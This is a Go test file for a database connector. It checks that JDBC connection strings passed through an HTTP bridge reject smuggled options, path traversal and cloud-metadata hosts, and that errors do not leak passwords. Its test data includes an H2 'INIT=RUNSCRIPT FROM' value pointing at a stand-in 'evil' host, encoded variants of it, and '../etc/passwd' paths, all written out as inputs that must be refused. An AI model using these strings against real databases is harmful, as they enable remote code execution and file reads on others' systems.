package connector

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func bridgeStandIn(t *testing.T, answer http.HandlerFunc) Bridge {
	t.Helper()
	server := httptest.NewServer(answer)
	t.Cleanup(server.Close)
	return Bridge{URL: server.URL, Token: "test-bridge-token"}
}

// Options inside a JDBC address can run code, so an address may only hold plain names.
func TestBridgeAddressesCarryNoOptions(t *testing.T) {
	var asked string
	bridge := bridgeStandIn(t, func(w http.ResponseWriter, r *http.Request) {
		if r.FormValue("url") != "" {
			asked = r.FormValue("url")
		}
		w.Write([]byte(`{"end":true}`))
	})
	for dsn, want := range map[string]string{
		"h2://sa:x@host/shop":                                "jdbc:h2:tcp://host:9092/shop",
		"h2://host/shop;INIT=RUNSCRIPT FROM 'http://evil/x'": "",
		"h2://host/shop%3BINIT=RUNSCRIPT":                    "",
		"h2://host/shop?INIT=RUNSCRIPT":                      "",
		"h2://host;x=1/shop":                                 "",
		"teradata://host/shop,LOGMECH=X":                     "",
		"teradata://host/shop":                               "jdbc:teradata://host/DATABASE=shop,DBS_PORT=1025",
		"sqlite://bridge/../etc/passwd":                      "",
		"sqlite://bridge/%2e%2e/etc/passwd":                  "",
		"sqlite://bridge/shops/one.db":                       "jdbc:sqlite:/data/shops/one.db",
		"informix://host/shop":                               "",
		"informix://host/shop?server=a;b=c":                  "",
		"informix://host/shop?server=one":                    "jdbc:informix-sqli://host:9088/shop:INFORMIXSERVER=one",
		"db2://host/SHOP?tls=true":                           "",
		"firebird://host/shop":                               "jdbc:firebirdsql://host:3050/shop",
		"firebird://host//data/shop.fdb":                     "jdbc:firebirdsql://host:3050//data/shop.fdb",
	} {
		asked = ""
		k, ok := kindAt(dsn)
		if !ok {
			t.Fatalf("no kind for %s", dsn)
		}
		open, _, err := k.open(network{allowPrivate: true, bridge: bridge}, k, dsn)
		if err == nil {
			_, err = open(context.Background())
		}
		if asked != want || (err == nil) != (want != "") {
			t.Errorf("%s asked for %q, want %q: %v", dsn, asked, want, err)
		}
	}
	k, _ := FindKind("h2")
	if _, _, err := k.open(network{bridge: bridge}, k, "h2://host/shop?tls=true"); err == nil {
		t.Error("the bridge was used where private networks are off")
	}
}

func TestHalfAnAnswerIsNoAnswer(t *testing.T) {
	for body, want := range map[string]string{
		"{\"columns\":[\"n\"]}\n{\"row\":[1]}\n":                       "stopped in the middle",
		"{\"columns\":[\"n\"]}\n{\"row\":[1]}\n{\"error\":\"gone\"}\n": "gone",
		"<html>": "does not know",
	} {
		bridge := bridgeStandIn(t, func(w http.ResponseWriter, _ *http.Request) { w.Write([]byte(body)) })
		if err := (&bridged{bridge: bridge}).ask(t.Context(), "select 1", nil, 0, func([]string, []json.RawMessage) error { return nil }); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%q gave %v", body, err)
		}
	}
	if err := (Bridge{}).post(t.Context(), "/run", nil, nil); err == nil || !strings.Contains(err.Error(), "not set up") {
		t.Errorf("no bridge gave %v", err)
	}
}

func TestFieldsWithDots(t *testing.T) {
	for _, c := range []struct{ dsn, table, field, wantTable, wantColumn string }{
		{"postgres://h/d", "customers", "public.customers.email", "customers", "email"},
		{"postgres://h/d", "crm.people", "sales.orders.note", "sales.orders", "note"},
		{"mongodb://h/d", "users", "users.contact.email", "users", "contact.email"},
		{"mongodb://h/d", "users", "orders.ship.to.name", "orders", "ship.to.name"},
		{"mongodb://h/d", "app.users", "app.users.contact.email", "app.users", "contact.email"},
		{"bigquery://key:x@p/d", "events", "events.user.email", "events", "user.email"},
	} {
		r := &Rules{databaseConfig{DSN: c.dsn, rule: rule{Table: c.table}}}
		if table, column, ok := r.split(c.field); !ok || table != c.wantTable || column != c.wantColumn {
			t.Errorf("%s in %s is %q and %q", c.field, c.dsn, table, column)
		}
	}
}

func TestTheBridgeReachesNoCredentials(t *testing.T) {
	calls := 0
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		calls++
		w.WriteHeader(http.StatusBadRequest)
		io.WriteString(w, `{"error":"cannot sign in with hunter2 at jdbc:h2"}`)
	}))
	defer server.Close()
	try := func(host string) string {
		c, err := Open("h2", json.RawMessage(`{"dsn":"h2://sa:hunter2@`+host+`/shop","table":"t","match_column":"email","key_column":"id","action":"delete"}`),
			Options{Identity: "email", AllowPrivateNetworks: true, Bridge: Bridge{URL: server.URL, Token: "a token of its own"}})
		if err != nil {
			t.Fatal(err)
		}
		return c.Test(t.Context()).Error()
	}
	for _, host := range []string{"169.254.169.254", "100.100.100.200"} {
		if said := try(host); !strings.Contains(said, "not allowed") || calls != 0 {
			t.Errorf("%s: %s, after %d calls", host, said, calls)
		}
	}
	if said := try("127.0.0.1"); calls == 0 || strings.Contains(said, "hunter2") {
		t.Errorf("after %d calls: %s", calls, said)
	}
}
